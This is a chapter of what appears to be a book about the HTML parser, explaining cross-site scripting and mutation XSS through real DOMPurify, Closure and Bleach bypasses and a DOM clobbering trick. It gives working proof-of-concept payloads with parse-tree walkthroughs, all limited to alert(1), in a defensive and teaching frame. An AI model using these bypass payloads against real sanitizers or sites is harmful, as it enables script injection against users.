---
layout: chapter.njk
title: Security implications
next: implementations
nextTitle: Implementations
toc: true
---
# Chapter 6. Security implications

![A drawing of a wasp crawling out of a hole in a chrysalis on a thorny twig.](/_assets/img/trogus.png)

In September 2024, CISA (the US Cybersecurity and Infrastructure Security Agency) and the FBI published a "Secure by Design" alert about cross-site scripting. It [says](https://www.cisa.gov/resources-tools/resources/secure-design-alert-eliminating-cross-site-scripting-vulnerabilities):

> Vulnerabilities like cross-site scripting (XSS) continue to appear in software, enabling threat actors to exploit them. However, cross-site scripting vulnerabilities are preventable and should not be present in software products.

Two months later, MITRE, the US nonprofit behind the CVE and CWE lists of vulnerabilities and weaknesses, [ranked](https://cwe.mitre.org/top25/archive/2024/2024_top25_list.html) cross-site scripting as the most dangerous software weakness of 2024, and it did so [again in 2025](https://cwe.mitre.org/top25/archive/2025/2025_cwe_top25.html). Why is a bug class that has been known for more than 25 years still at the top? And what does it have to do with the HTML parser?

Quite a lot, as it turns out. Cross-site scripting happens when someone else's bytes end up being read by the HTML parser as markup. Preventing it means knowing exactly how the parser will read them, and the previous chapters have shown that this is not always obvious. This chapter looks at the HTML parser from an attacker's point of view: how markup is generated and sanitized, how the parser and the serializer can be made to disagree with each other, what happens when the parser changes, and what the web platform now offers to defend against all of this.

## A crash course in web security

If you're not well-versed in security, here's what you need to know to follow the rest of this chapter.

Browsers keep websites apart: script on one site can't read what another site shows the user. This is the [_same-origin policy_](https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Same-origin_policy). But a page's own script can do anything the page can, e.g., read the user's messages, or send requests to the site as the logged-in user to change their password. Cross-site scripting gets around the same-origin policy by getting someone else's script into the site's own page, where it runs with the same access as the site's own script.

It's one kind of _injection_: data ends up being read as code. SQL injection does the same to database queries, and OS command injection to shell commands. The _attacker_ is whoever controls the injected data, and the data itself is the _payload_. A payload that gets past a defense, such as a sanitizer, is a _bypass_, and a trick for getting script to run is often called a _vector_. The payloads in write-ups, and in this chapter, usually run `alert(1)`, which only shows a dialog: it's a harmless way to prove that script runs, and if `alert(1)` can run, so can anything else.

Most of the bugs in this chapter were found by security researchers, independent ones or ones at companies like Cure53, PortSwigger and Sonar. They usually report a bug to whoever maintains the software, and publish a write-up once it's fixed. Many companies pay for such reports, in _bug bounty_ programs of their own, like Google's [Vulnerability Reward Program](https://bughunters.google.com/) (VRP), or through platforms like [HackerOne](https://www.hackerone.com/).

A _vulnerability_ is a specific bug in a specific product, e.g., in a version of {% ref "security", "DOMPurify" %}, and it usually gets a [_CVE_](https://www.cve.org/) identifier (for Common Vulnerabilities and Exposures), like [CVE-2020-26870](https://www.cve.org/CVERecord?id=CVE-2020-26870). A _weakness_ is the kind of mistake behind a vulnerability, i.e., the bug class, and MITRE's [_CWE_](https://cwe.mitre.org/) list (Common Weakness Enumeration) gives each one a number: cross-site scripting is [CWE-79](https://cwe.mitre.org/data/definitions/79.html). A CVE record can say which weaknesses it's an instance of, and so can the US [_National Vulnerability Database_](https://nvd.nist.gov/) (NVD), which adds its own analysis to CVE records.

## HTML injection

Michał Zalewski [describes](https://lcamtuf.coredump.cx/postxss/) the basic problem like this:

> the underlying code inserts attacker-controlled variables into the output stream without properly screening them for syntax control characters. Such a mistake allows the party controlling the offending input to alter the structure - and thus the meaning - of the produced document.

There is a whole family of bugs that follow from this:

* **Cross-site scripting (XSS).** The injected markup runs script, e.g., `<img src onerror=alert(1)>`. It's _reflected_ when the server includes data from the request in the response, _stored_ when the data is saved and shown to other users later, and _DOM-based_ when the page's own script takes data from, e.g., the URL and passes it to something like `innerHTML`. Amit Klein [named](http://www.webappsec.org/projects/articles/071105.shtml) the third kind in 2005: "the ones that do not rely on sending the malicious data to the server in the first place!"

* **Markup injection without script.** If script is blocked, e.g., by a sanitizer or a {% ref "security", "Content Security Policy" %} (both described later in this chapter), injected markup can still do damage. Zalewski's 2011 article "Postcards from the post-XSS world" catalogs the techniques: _dangling markup_ (an unterminated attribute value that swallows the rest of the page, including any secret tokens, into a URL), injected forms that capture passwords, and a `base` element that hijacks relative URLs.

* **CSS injection.** Injected style sheets can leak attribute values and text, e.g., with attribute selectors and background images ([Heiderich et al., 2012](https://doi.org/10.1145/2382196.2382276)).

* **DOM clobbering.** Markup with `id` or `name` attributes can overwrite JavaScript globals and properties that the page's script relies on. Khodayari and Pellegrino [found](https://publications.cispa.de/articles/conference_contribution/It_s_DOM_Clobbering_Time_Attack_Techniques_Prevalence_and_Defenses/24614682) "9,467 vulnerable data flows across 491 affected sites" in the top 5,000 sites in 2023.

* **Script gadgets.** Harmless-looking markup that the page's own JavaScript (typically a framework that looks for, e.g., `data-` attributes) turns into script execution. Lekies et al. [found](https://doi.org/10.1145/3133956.3134091) such gadgets on "19.88% of all domains" in their 2017 data set.

* **Mutation XSS (mXSS).** Markup that a sanitizer considers safe, but which changes meaning when it's serialized and parsed again. This is where the HTML parser itself becomes the problem, and it's the main topic of this chapter.

### How common is XSS?

MITRE's [CWE Top 25](https://cwe.mitre.org/top25/) ranks software weaknesses by how often they show up in CVE records, weighted by severity. Cross-site scripting is CWE-79:

| List | CWE-79's rank | #1 |
|---|---|---|
| 2019 | #2 | CWE-119 (buffer errors) |
| 2020 | #1 | CWE-79 |
| 2021 | #2 | CWE-787 (out-of-bounds write) |
| 2022 | #2 | CWE-787 |
| 2023 | #2 | CWE-787 |
| 2024 | #1 | CWE-79 |
| 2025 | #1 | CWE-79 |

In 2025, its score [was](https://cwe.mitre.org/top25/archive/2025/2025_cwe_top25.html) 60.38, more than double that of the next weakness on the list, SQL injection, at 28.72.

The OWASP Top 10, a list of the most critical security risks to web applications from the nonprofit Open Worldwide Application Security Project (OWASP), had XSS as its own category [in 2017](https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS)) ("found in around two thirds of all applications"), and merged it into ["Injection" in 2021](https://top10.owasp.org/2021/A03_2021-Injection/). On the bug bounty platforms, it has been the most commonly reported vulnerability type for years, but a cheap one: in 2020, HackerOne's [average bounty](https://www.hackerone.com/press-release/organizations-paid-hackers-235-million-these-10-vulnerabilities-one-year-4) for XSS was $501.

To see the trend over a longer time, I computed the share of XSS among the CVEs in NVD's data feeds, by the year they were published, and compared it with a set of memory-safety weaknesses, where a program in a language like C or C++ reads or writes memory that it shouldn't (use after free, out-of-bounds read and write, and so on). This is computed with the script in [`tools/nvd-cwe-by-year.py`](https://github.com/zcorpan/html-parser-book/blob/main/tools/nvd-cwe-by-year.py). A CVE counts for a weakness if any weakness entry, NVD's or the reporter's, lists it.

{% nvdChart nvdCwe, "share" %}

For about 20 years, XSS has been about 9% to 19% of the CVEs that have a weakness assigned, and the most common or second most common single weakness every year except 2016. (NVD's own "CWE over time" charts show XSS dropping sharply after 2023, but that's because they only count weaknesses assigned by NVD itself, and NVD has had an analysis backlog since 2024.)

The total number of CVEs more than doubled in 2026. The published explanations all point to AI-assisted bug hunting; The Register [summed it up](https://www.theregister.com/security/2026/11/13/this-years-bug-count-just-passed-100k/5309882) as "the reason can be summed up in two letters: AI." The number of XSS CVEs didn't go down, though. XSS's share halved because other weaknesses, especially memory-safety bugs in large C and C++ code bases, grew much faster.

{% nvdChart nvdCwe, "count" %}

Counts like these measure what gets reported, not how much damage is done. Many XSS CVEs are for open source software like WordPress plugins, which is easy to test and gets CVE identifiers, while XSS in a big web application usually never gets one. And XSS is reported a lot more than it's exploited in actual attacks ("in the wild"): in the 2025 CWE Top 25, CWE-79 had 7 CVEs in CISA's [Known Exploited Vulnerabilities catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), against 20 for OS command injection.

For browsers themselves, the picture is different. The Chromium project [finds](https://www.chromium.org/Home/chromium-security/memory-safety/) that "around 70% of our serious security bugs are memory safety problems", and Microsoft [says](https://www.microsoft.com/en-us/msrc/blog/2019/07/a-proactive-approach-to-more-secure-code) the same about its CVEs. So XSS is a problem in web applications, not so much in the browser. But the browser's HTML parser decides what an application's output means, which makes the parser the place where the two meet.

## Generating markup safely

The most common way to generate HTML is to concatenate strings:

```js
html += '<p class="comment">' + escapeHTML(comment) + '</p>';
```

This works as long as every value is escaped, in the right way for where it ends up, exactly once. One forgotten call is enough for an XSS bug. Escaping twice is the opposite mistake, and an easy one to make, e.g., when a value is escaped before it's stored and again when it's output, or when a template engine escapes a value that was already escaped. That's not unsafe, but it's still broken, and the user sees it: "Tom & Jerry" shows up as "Tom &amp;amp; Jerry". Escaping for the wrong context isn't enough either: HTML escaping doesn't help in a `javascript:` URL, and inside a `script` or `style` element, character references aren't decoded at all, so "`&lt;`" stays "`&lt;`" and "`</script>`" ends the element regardless of escaping.

Henri Sivonen's 2005 essay [HOWTO Avoid Being Called a Bozo When Producing XML](https://hsivonen.fi/producing-xml/) argues for a different approach: don't use text-based templates, and don't print markup. Instead, build a tree (or emit events in tree order), and let one serializer do all of the escaping. Its methods "always take unescaped strings and escape attribute values and character data", and then "the notorious escaping problem just vanishes!"

I should confess that this book is produced the bozo way, twice over. The website is generated from string-based templates, and the scripts that make the EPUB and the print edition take that HTML and rewrite it with regular expressions. The EPUB is XML, at that. Don't mention the double escaping. I did it [once](https://github.com/zcorpan/html-parser-book/commit/bd429e026804849c7de5920fc676a34c95da87d0), but I think I got away with it all right. <!-- Well, twice: https://github.com/zcorpan/html-parser-book/commit/58b5da20c7e288dd55122ec90f7300f2835fabec -->

The tree approach carries over to HTML, but in neither XML nor HTML does every tree survive being serialized and parsed again. In XML, DOM methods can build a comment whose data contains "`--`", and `XMLSerializer` writes it out as is. Usually, the result isn't well-formed and parsing it fails, but a comment containing "`--><img src="" onerror="alert(1)"/>`" in an XHTML document parses back as an empty comment, an HTML `img` element and the text "`-->`". In HTML, parsing never fails, but it can give a different tree, and there are many more such cases (see {% ref "serializing", "It doesn't round-trip" %} in {% ref "serializing", "Chapter 5. Serializing" %}). A `p` element containing a `ul` element, a `style` element containing the text "`</style>`", or a comment containing "`-->`" can all be built with DOM methods, and the HTML parser itself produces trees that don't survive either, e.g., one with a `plaintext` element.

The third approach is a template system that understands the HTML syntax, and escapes each value for its context: text, attribute value, URL, CSS or JavaScript. Google's [Closure Templates](https://github.com/google/closure-templates/blob/a3fcd6aa53974477ad3c0559f71e773381e0eea3/documentation/dev/security.md), Go's [`html/template`](https://pkg.go.dev/html/template) and [Angular](https://angular.dev/best-practices/security) work like this. Christoph Kern [reported](https://cacm.acm.org/research/securing-the-tangled-web/) that a Google application with "more than 1,000 HTML templates" had 31 XSS bugs in 2012, and that after migrating to strictly contextual auto-escaping templates in 2013, "only four XSS bugs were filed in the year to mid-2014, and none at all in the first half of 2014."

Note that a contextual auto-escaping template engine has a model of the HTML tokenizer built in: it has to know whether a value ends up in an attribute value or in text, or in a `script` element. That model is only correct if it agrees with the HTML parser.

## Sanitizing HTML

Sometimes, an application needs to accept HTML from users, e.g., for comments with formatting or for HTML email. Then escaping is not an option, and the markup has to be _sanitized_: parsed, filtered with an allowlist of elements and attributes, and output again.

Regular expressions can't do this. The same bytes mean different things depending on the tokenizer state (data, RCDATA, RAWTEXT, script data, comment, CDATA section) and on whether they're in foreign content, and the tree builder's error recovery can create structure that wasn't in the markup. A sanitizer has to parse the markup with the same algorithm as the browser, in the same context, with the same scripting flag, and know which namespace each element is in, e.g., an HTML `style` element versus an SVG `style` element.

### Server-side sanitizers

Many server-side sanitizers don't use an HTML parser that implements the HTML standard's algorithm. [HTML Purifier](https://github.com/ezyang/htmlpurifier/blob/master/library/HTMLPurifier/Lexer.php) (PHP) and Python's [html-sanitizer](https://github.com/matthiask/html-sanitizer/blob/main/README.rst) use libxml2, whose HTML parser has its own tree construction algorithm and doesn't support foreign content. Node.js's [sanitize-html](https://github.com/apostrophecms/sanitize-html/blob/main/package.json) uses [htmlparser2](https://github.com/fb55/htmlparser2), which, as Sonar [points out](https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/), says of itself: "If you need strict HTML spec compliance, have a look at parse5". The [OWASP Java HTML Sanitizer](https://github.com/OWASP/java-html-sanitizer/blob/main/README.md) has its own lexer, by design: it aims for output "in a sub-set of HTML that commonly used HTML parsers will agree on the meaning of".

Others use a spec-compliant parser, but one that may be out of date. Python's [Bleach](https://github.com/mozilla/bleach) uses [html5lib](https://github.com/html5lib/html5lib-python), which hasn't been actively maintained for years. In January 2023, Bleach's maintainer Will Kahn-Greene [deprecated](https://bluesock.org/~willkg/blog/dev/bleach_6_0_0_deprecation.html) it:

> Bleach sits on top of html5lib which is not actively maintained. It is increasingly difficult to maintain Bleach in that context and I think it's nuts to build a security library on top of a library that's not in active development.

Any difference between how the sanitizer parses and how the browser parses is a potential bypass: the sanitizer approves one tree, and the browser builds another from the same bytes. Sonar's Yaniv Nizry [put it](https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/) like this: "it is impossible to avoid differentials when HTML is parsed not in the same place where the content is eventually rendered. For that reason, server-side sanitizers are prone to fail."

### DOMPurify

[DOMPurify](https://github.com/cure53/DOMPurify), by Mario Heiderich of Cure53, takes a different approach: it runs in the browser and uses the browser's own parser, via `DOMParser`. So the sanitizer and the browser use the same parser. Is the problem solved, then?

Not quite. The typical use looks like this:

```js
element.innerHTML = DOMPurify.sanitize(dirty);
```

DOMPurify parses the markup, removes what's not allowed, and serializes the tree to a string. Then `innerHTML` parses that string again. So the markup is parsed twice, and the second time, it's the serialization of the first parse, not the original markup. If the two parses don't produce the same tree, what the sanitizer checked is not what ends up in the page.

## Mutation XSS

In 2013, Mario Heiderich and others published the paper [mXSS Attacks: Attacking well-secured Web-Applications by using innerHTML Mutations](https://cure53.de/fp170.pdf). Its abstract starts:

> Back in 2007, Hasegawa discovered a novel Cross-Site Scripting (XSS) vector based on the mistreatment of the backtick character in a single browser implementation. This initially looked like an implementation error that could easily be fixed. Instead, as this paper shows, it was the first example of a new class of XSS vectors, the class of mutation-based XSS (mXSS) vectors, which may occur in innerHTML and related properties.

The backtick case was IE's serializer leaving out the quotes around an attribute value that started with a backtick, which IE's parser then read as the end of the value. Those were serializer bugs in one engine, and the HTML standard's serializer, which always uses double quotes, doesn't have them. But mXSS didn't go away. The HTML standard's own serializer section [warns](https://html.spec.whatwg.org/multipage/parsing.html#serialising-html-fragments) about it:

> This can enable cross-site scripting attacks. An example of this would be a page that lets the user enter some font family names that are then inserted into a CSS `style` block via the DOM and which then uses the `innerHTML` IDL attribute to get the HTML serialization of that `style` element: if the user enters "`</style><script>attack</script>`" as a font family name, `innerHTML` will return markup that, if parsed in a different context, would contain a `script` node, even though no `script` node existed in the original DOM.

Every modern mXSS case needs two things: a place where markup can sit inertly as text in the first parse and that the serializer writes out as is, and something that makes the second parse read that text as markup. Text in a `style` element is one such place: it's not escaped when serialized. Attribute values were another, until 2025 (see {% ref "serializing", "`<` and `>` in attribute values" %}). Comments and processing instructions are more. And what makes the second parse different is usually a namespace change: the text was in an HTML element the first time, and is in an SVG or MathML element the second time, or the other way around. The namespace can also change an element's name: outside of foreign content, the parser renames an `image` start tag to `img` (see {% ref "parser", "The `image` parser macro" %}), so an SVG `image` element that ends up in HTML on the second parse comes back as an HTML `img` element. Let's look at some real cases.

### `<svg></p>`

In September 2019, Michał Bentkowski [found](http://web.archive.org/web/20201221215249/https://research.securitum.com/dompurify-bypass-using-mxss/) a bypass of DOMPurify 2.0.0 in Chrome:

```html
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
```

At the time, a `</p>` end tag in foreign content was handled by the "in body" insertion mode, and "in body" handles a stray `</p>` end tag by inserting an empty `p` element. So in Chrome 77, as Bentkowski put it, "`<svg></p>` was rewritten to `<svg><p></p></svg>` by the browser". The `p` element was inserted *inside* the `svg` element, so the `style` element after it was an SVG `style` element, with an SVG `a` element as its child:

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── (svg) svg
            ├── p
            └── (svg) style
                └── (svg) a id="</style><img src=1 onerror=alert(1)>"
```

The `img` start tag was just part of an attribute value, so DOMPurify had nothing to remove, and serialized:

```html
<svg><p></p><style><a id="</style><img src=1 onerror=alert(1)>"></a></style></svg>
```

But a `p` *start* tag in foreign content is in the list of tags that break out of foreign content (see {% ref "parser", "The foreign lands: SVG and MathML" %}). So when this is parsed again, the `p` element ends the `svg` element, and the `style` element is an HTML `style` element. Its text ends at the first `</style>`, which is inside what used to be an attribute value, and the `img` element is a real element:

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        ├── (svg) svg
        ├── p
        ├── style
        │   └── #text: <a id="
        ├── img src="1" onerror="alert(1)"
        └── #text: ">
```

The parser produced a tree that it couldn't produce again from its own serialization. That's a spec bug, which Mason Freed reported in [whatwg/html#5113](https://github.com/whatwg/html/issues/5113): "Blink leaves the `<p>` or `<br>` inside `<svg>`. Webkit leaves the `<p>` or `<br>` inside `<svg>`. Gecko (correctly?) moves the `<p>` or `<br>` outside the `<svg>`." In 2021, I [changed](https://github.com/whatwg/html/commit/681c8849147e0a996be64af2ad0b8044a0aac4f7) the spec so that `</p>` and `</br>` end tags break out of foreign content, too. Today, the original payload gives the DOM tree above already in the first parse, where the sanitizer sees the `img` element and removes it.

### Nested forms and `mglyph`

A year later, in September 2020, Bentkowski [found](http://web.archive.org/web/20201221055043/https://research.securitum.com/mutation-xss-via-mathml-mutation-dompurify-2-0-17-bypass/) another DOMPurify bypass ([CVE-2020-26870](https://www.cve.org/CVERecord?id=CVE-2020-26870)), which works in every browser that follows the spec:

```html
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
```

Let's walk through the first parse.

1. `<form>`: Insert an HTML `form` element, and set the `form` element pointer to it.

2. `<math>`: Insert a MathML `math` element.

3. `<mtext>`: Insert a MathML `mtext` element. This is a MathML text integration point.

4. `</form>`: This goes to the "in body" insertion mode's `form` end tag handling, which first sets the `form` element pointer to null, and then checks if the `form` element is in scope. It isn't, because `mtext` is in the list of elements that end the scope (see {% ref "parser", "The foreign lands: SVG and MathML" %}). So the token is ignored, but the `form` element pointer is already null.

5. `<form>`: The current node is a MathML text integration point, so this is handled as HTML. The `form` element pointer is null, so a second `form` element is inserted, inside the `mtext` element (see {% ref "parser", "Forms" %}).

6. `<mglyph>`: The current node is now an HTML `form` element, so this is an HTML `mglyph` element.

7. `<style>`: An HTML `style` element. The tokenizer switches to the *RAWTEXT state*, so the rest of the input is text.

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── form
            └── (math) math
                └── (math) mtext
                    └── form
                        └── mglyph
                            └── style
                                └── #text: </math><img src onerror=alert(1)>
```

Nothing to remove here: the `img` start tag is text in a `style` element. The serialization doesn't escape text in a `style` element, so it doesn't matter that `<` and `>` are now escaped in attribute values:

```html
<form><math><mtext><form><mglyph><style></math><img src onerror=alert(1)></style></mglyph></form></mtext></math></form>
```

Now the second parse:

1. `<form>`, `<math>`, `<mtext>`: As before.

2. `<form>`: The `form` element pointer is not null this time, so the start tag is ignored. Nested forms can't be created this way.

3. `<mglyph>`: The current node is the `mtext` element, and `mglyph` is one of the two exceptions (with `malignmark`) that stay MathML in a MathML text integration point. So it's a MathML `mglyph` element.

4. `<style>`: The current node is a MathML element, so this is a MathML `style` element, and the tokenizer stays in the *data state*.

5. `</math>`: Pops elements until the `math` element has been popped.

6. `<img src onerror=alert(1)>`: An HTML `img` element, with an event handler that runs.

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── form
            ├── (math) math
            │   └── (math) mtext
            │       └── (math) mglyph
            │           └── (math) style
            └── img src="" onerror="alert(1)"
```

Bentkowski called this "basically a spec-compliant mutation". The nested form is one of the HTML standard's own examples of a tree that doesn't round-trip; the `mglyph` element turns that into a namespace change, and the `style` element turns the namespace change into markup. DOMPurify fixed it by checking that each element's namespace makes sense for its parent's namespace, so that an HTML `mglyph` in an HTML `form` in a MathML `mtext` is removed. But at the level of the HTML standard, this payload still mutates today. So does a [variant](https://twitter.com/pwntheweb/status/1307929537749999616) using foster parenting instead of nested forms, which was found the day after:

```html
<math><mtext><table><mglyph><style><math><table id="</table>"><img src onerror=alert(1)">
```

As posted, the payload doesn't quite work: the trailing "`"`" ends up in the `onerror` attribute's value, which makes the script a syntax error. Without it, the second parse has a working HTML `img` element.

Bentkowski's advice in 2020 was to avoid the second parse altogether: the `element.innerHTML = DOMPurify.sanitize(html)` pattern "Is prone to mutation XSS-es by design and it's just a matter of time to find another instances. I strongly suggest that you pass `RETURN_DOM` or `RETURN_DOM_FRAGMENT` options to DOMPurify, so that the serialize-parse roundtrip is not executed."

### Comments in raw text

In October 2020, Gareth Heyes [combined](https://portswigger.net/research/bypassing-dompurify-again-with-mutation-xss) the `mglyph` trick with a comment:

```html
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">
```

In the first parse, the `mglyph` element is foster-parented out of the `table` element, as an HTML element (see {% ref "parser", "Tables and foster parenting" %}). The HTML `style` element contains the text "`<!--`", and the `img` element has a harmless `title` attribute:

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── (math) math
            └── (math) mtext
                ├── mglyph
                │   ├── style
                │   │   └── #text: <!--
                │   └── img title="--><img src=1 onerror=alert(1)>"
                └── table
```

When this is serialized, the `mglyph` element is a direct child of the `mtext` element, so in the second parse it's a MathML `mglyph` element, and the `style` element is a MathML `style` element. In foreign content, "`<!--`" starts a real comment, which ends at the first "`-->`":

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── (math) math
            └── (math) mtext
                ├── (math) mglyph
                │   └── (math) style
                │       └── #comment: </style><img title="
                ├── img src="1" onerror="alert(1)"
                ├── #text: ">
                └── table
```

In 2020, that was in the `title` attribute's value, and what came after it was a new `img` element. Today, the attribute value is serialized as `title="--&gt;&lt;img src=1 onerror=alert(1)&gt;"`, so the comment never finds its "`-->`", and swallows the rest of the input. This is one of the cases that escaping `<` and `>` in attribute values fixed.

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── (math) math
            └── (math) mtext
                └── (math) mglyph
                    └── (math) style
                        └── #comment: </style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;"></mglyph><table></table></mtext></math>
```

### Google Search and `noscript`

In early 2019, Masato Kinugawa found an XSS in Google Search, of all places. The sanitizer, in Google's Closure Library, parsed the markup with `innerHTML` on a `template` element. The `template` element's contents belong to a document without a browsing context, and in Chrome and Safari, the parser has scripting disabled there (see {% ref "scripting", "The scripting flag and the `noscript` element" %}). So `noscript` is parsed as a normal element, and its contents as markup. The payload ([as reported by Acunetix](https://www.acunetix.com/blog/web-security-zone/mutation-xss-in-google-search/)) was:

```html
<noscript><p title="</noscript><img src onerror=alert(1)>">
```

Parsed as a fragment, the way `innerHTML` parses it, with scripting disabled, this is a `noscript` element with a `p` element whose `title` attribute contains some text that looks like markup. All allowed:

```dom-tree
#document-fragment
└── noscript
    └── p title="</noscript><img src onerror=alert(1)>"
```

But in the page, the parser has scripting enabled, and the *RAWTEXT state* for `noscript` ends at the first `</noscript>`:

```dom-tree
#document-fragment
├── noscript
│   └── #text: <p title="
├── img src="" onerror="alert(1)"
├── #text: ">
└── p
```

Why did this work? Closure's sanitizer had used `XMLSerializer` to turn the sanitized tree back into a string, which escapes `<` in attribute values. In September 2018, that was [changed](https://github.com/google/closure-library/commit/16201e8c00b98aa4d46a2c6830006ed4608532f4) to `innerHTML`, because IE's `XMLSerializer` wrote `/>` on empty elements. That made the `title` attribute's value come out unescaped. The change was [reverted](https://github.com/google/closure-library/commit/c79ab48e8e962fee57e68739c00e16b9934c0ffa) on February 22, 2019, with the commit message "This introduced an XSS in GWS." (GWS is Google Web Server, i.e., Search.) Acunetix's write-up asked: "Are you sure that your website is safe from Cross-site Scripting if Google Search was not for five months?"

Today, `<` and `>` are escaped in attribute values, so this exact payload is dead. But the underlying problem, that `noscript` is parsed differently depending on where the parser runs, isn't. This variant, which was [reported](https://checkmarx.com/blog/vulnerabilities-discovered-in-mozilla-bleach/) for Bleach ([CVE-2020-6802](https://www.cve.org/CVERecord?id=CVE-2020-6802)), doesn't use an attribute at all:

```html
<noscript><style></noscript><img src onerror=alert(1)>
```

With scripting disabled, this is a `noscript` element containing an HTML `style` element containing text. The text is serialized as is, and with scripting enabled, the `noscript` element ends at the `</noscript>` inside it:

```dom-tree
#document-fragment
├── noscript
│   └── #text: <style>
└── img src="" onerror="alert(1)"
```

So a sanitizer that parses with scripting disabled (e.g., in a `DOMParser` document, which has scripting disabled) and a page with scripting enabled read this differently. In 2023, I [proposed](https://github.com/whatwg/html/issues/9426) that the scripting flag should only be off when the user has actually disabled scripting: "I think it's not great that `noscript` is parsed differently for different documents that can be accessed from script." It's still a proposal. Meanwhile, the safest thing a sanitizer can do is to parse with scripting enabled and remove `noscript` elements.

## Clobbering with hoisted attributes

In November 2022, Gareth Heyes found a site that read a domain name from the page, and used it to load a script in a service worker ([Hijacking service workers via DOM Clobbering](https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering)):

```html
<div style="display: none;" id="cdnDomain">example.com</div>
```

The script read it with `document.getElementById('cdnDomain').innerText`. An attacker who can inject markup later in the page can't add another element with the same `id` before this one. Or can they?

> At first we thought you would require an element before the cdnDomain div in order to exploit it, however we discovered that's not necessarily the case. You can clobber the results of a `document.getElementById()` call if you inject a `<html>` or `<body>` tag with the same id attribute.

That's the attribute hoisting from {% ref "parser", "Hoisting attributes" %}. An `html` start tag in "in body" says:

> Parse error.
>
> If there is a `template` element on the stack of open elements, then ignore the token.
>
> Otherwise:
>
> Let |htmlElement| be the top element of the stack of open elements.
>
> For each |attribute| on the token:
>
> [...] If |htmlElement| does not have an attribute whose name is |attribute|'s name, then add |attribute|'s name and its corresponding value to |htmlElement|.

So this markup, anywhere in the page, adds an `id` attribute to the root `html` element:

```html
<p><html id="cdnDomain">clobbered</html>
```

The `html` element comes before every other element in tree order, so `getElementById()` now returns it, and its `innerText` is the visible text of the whole page. The same works with a `body` start tag, and inside SVG, too: `body` is in the list of tags that break out of foreign content, so `<svg><body id=cdnDomain>` reaches "in body" and is hoisted. `html` isn't in that list, so in SVG it needs an HTML integration point first, like `<svg><foreignObject><html id=cdnDomain>`. And it's not just `id`: any attribute is hoisted, so `<body class=x>` makes `document.querySelector('.x')` return the `body` element.

This only happens when parsing a whole document, e.g., for markup injected on the server. In fragment parsing (`innerHTML`), and in DOMPurify, which returns only the `body` element's contents, the hoisted attributes end up on an element that is not part of the result, so they disappear.

## XML is not HTML

Some applications sanitize content as XML, e.g., an uploaded SVG file, and then use it in an HTML page. Several XML constructs are parsed differently by the HTML parser, and each string below is well-formed XML in which an XML parser sees nothing but a processing instruction, a comment or a CDATA section, but in which the HTML parser sees an `img` element:

| Markup | XML sees | HTML sees |
|---|---|---|
| `<?x ><img src="" onerror="alert(1)"/>?>` | A processing instruction with the data `><img src="" onerror="alert(1)"/>` | A processing instruction with empty data, ending at the first "`>`", then an `img` element |
| `<!--><img src="" onerror="alert(1)"/>-->` | A comment | An empty comment (`<!-->`), then an `img` element |
| `<![CDATA[ ><img src onerror=alert(1)> ]]>` | A CDATA section | Outside foreign content, a bogus comment ending at the first "`>`", then an `img` element |

In 2024, Slonser and RyotaK [used](https://flatt.tech/research/posts/bypassing-dompurify-with-good-old-xml/) these for bypasses of DOMPurify, which can sanitize XML documents. RyotaK's first one exploited the fact that a processing instruction's `nodeName` is its target, so `<?img ><img src onerror=alert(1)>?>` contained a node named "img". DOMPurify now removes processing instructions and CDATA sections, and has a `SAFE_FOR_XML` option, on by default, which among other things removes attributes whose values contain "`-->`" or a `style` or `title` end tag.

The general rule is to sanitize content as the type it will be used as. A string that is safe as XML is not necessarily safe as HTML, and processing instructions in HTML end at the first "`>`", unlike in XML.

For an SVG file that is stored as `image/svg+xml` and also inlined in HTML pages, like the one in {% ref "serializing", "It doesn't round-trip" %}, there are two options. One is to keep two sanitized copies: one sanitized as XML, to serve as an image, and one sanitized as an HTML fragment, to inline. The other is to keep only the XML file, and, when inlining it, parse it as XML, sanitize the tree again with rules for HTML, and serialize it as HTML.

Either way, the XML file has to be sanitized as if it will run script. An SVG image loaded with `img` doesn't run script, but nothing stops the user from opening the image in a new tab, where it does. So why sanitize again for HTML? Because the XML rules aren't enough once the tree is used as HTML:

* **Nodes that the HTML parser reads differently.** The HTML serializer writes a processing instruction's data as is, so one whose data contains "`>`" ends early when it's parsed again, as in the table above.

* **Other namespaces.** XML can carry metadata in other namespaces, e.g., RDF, or elements and attributes that an editor like Inkscape adds. The HTML parser only creates elements in the HTML, SVG and MathML namespaces, so these come back as SVG elements and plain attributes with a colon in their name, which is not the tree that was sanitized.

* **Sharing the page.** Inlined SVG is not a document of its own. Its `style` elements apply to the whole page, its `id` attributes can clobber the page's globals (see {% ref "security", "HTML injection" %}), and its `use` elements can reference elements elsewhere in the page. None of that is a problem in a standalone SVG file.

### Styles in inlined SVG

Inlined SVG can be a problem even with all script removed. This is not XSS, but it matters for SVG in particular, since SVG files often come with their own styles, and a `style` element in inlined SVG applies to the whole page.

One fix is to wrap the style sheet in `@scope { ... }`. Without a selector, `@scope` limits its style rules to the `style` element's parent, e.g., the `svg` element, and its descendants. (This is also what a `style` element in `body` needs to be conforming, since [2026](https://github.com/whatwg/html/pull/13007).) It does no harm in the standalone file, so both versions can have it.

`@scope` only scopes style rules, though. Some at-rules are global to the page wherever they are, e.g., `@font-face`, `@keyframes` and `@property`, which define fonts, animations and custom properties that the page's own styles can pick up, and which can override the page's definitions with the same names. And the SVG can still style itself, e.g., with `position: fixed` and a size that covers the viewport, to sit on top of the page and get the clicks that the user meant for something else. SVG has links too, so such an overlay can send those clicks to another site.

So for untrusted SVG, roughly from most to least isolated:

* **Use `img`.** The SVG runs no script, its styles stay inside the image, and it can't be interacted with.

